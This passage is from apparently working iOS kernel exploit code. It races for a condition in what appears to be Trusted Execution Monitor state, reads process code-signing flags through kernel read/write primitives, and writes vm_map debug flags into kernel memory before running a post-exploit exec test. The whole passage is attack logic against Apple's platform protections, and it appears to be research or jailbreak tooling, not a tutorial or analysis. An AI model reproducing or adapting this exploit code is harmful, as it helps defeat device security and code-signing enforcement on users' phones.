                            (unsigned long long)wOK, (unsigned long long)landed, allowAfter, (unsigned long long)gECycles);
              }
              if (elapsed >= 30.0) {
                  TXMP1_LOG(@"RACE ended 30s wOK=%llu landed=%llu allowByte=%u", (unsigned long long)wOK, (unsigned long long)landed, allowAfter);
                  break;
              }
          }
      }

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      gEStop = 1;
      __sync_synchronize();
      pthread_join(wth, NULL);
      uint32_t csflagsEnd = 0;
      TXMP1Read(procRO + 0x24, &csflagsEnd, 4);
      TXMP1_LOG(@"FINAL allowByte=%u csflags=%#x (init=%#x)", allowAfter, csflagsEnd, csflags0);
      free(buf);

      if (allowAfter & 1) {
          // Set vm_map debug flags on ordinary RW vm_map struct (plain str flags, verified non-SPTM)
          uint64_t f8q = TXMP1Read64(map + 0xf8);
          uint64_t newF8 = (f8q | 0x800ULL) & ~0x4ULL;
          TXMP1_LOG(@"vm_map+0xf8 before=%#llx afterTarget=%#llx", (unsigned long long)f8q, (unsigned long long)newF8);
          if (f8q != newF8) {
              int ws = krw_kwrite64_exact_noreadback(map + 0xf8, newF8);
              uint64_t f8After = TXMP1Read64(map + 0xf8);
              TXMP1_LOG(@"vm_map+0xf8 write status=%d now=%#llx", ws, (unsigned long long)f8After);
          }
      }

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      if ((allowAfter & 1) && ds == KRWStatusOK) {
          // Safe now: socket queues restored, SIGKILL cannot panic phone. Runner keeps stream open 4s after DONE.
          P1lPostDeinitExecTest();
      }
      finish(ds == KRWStatusOK);
    });
}
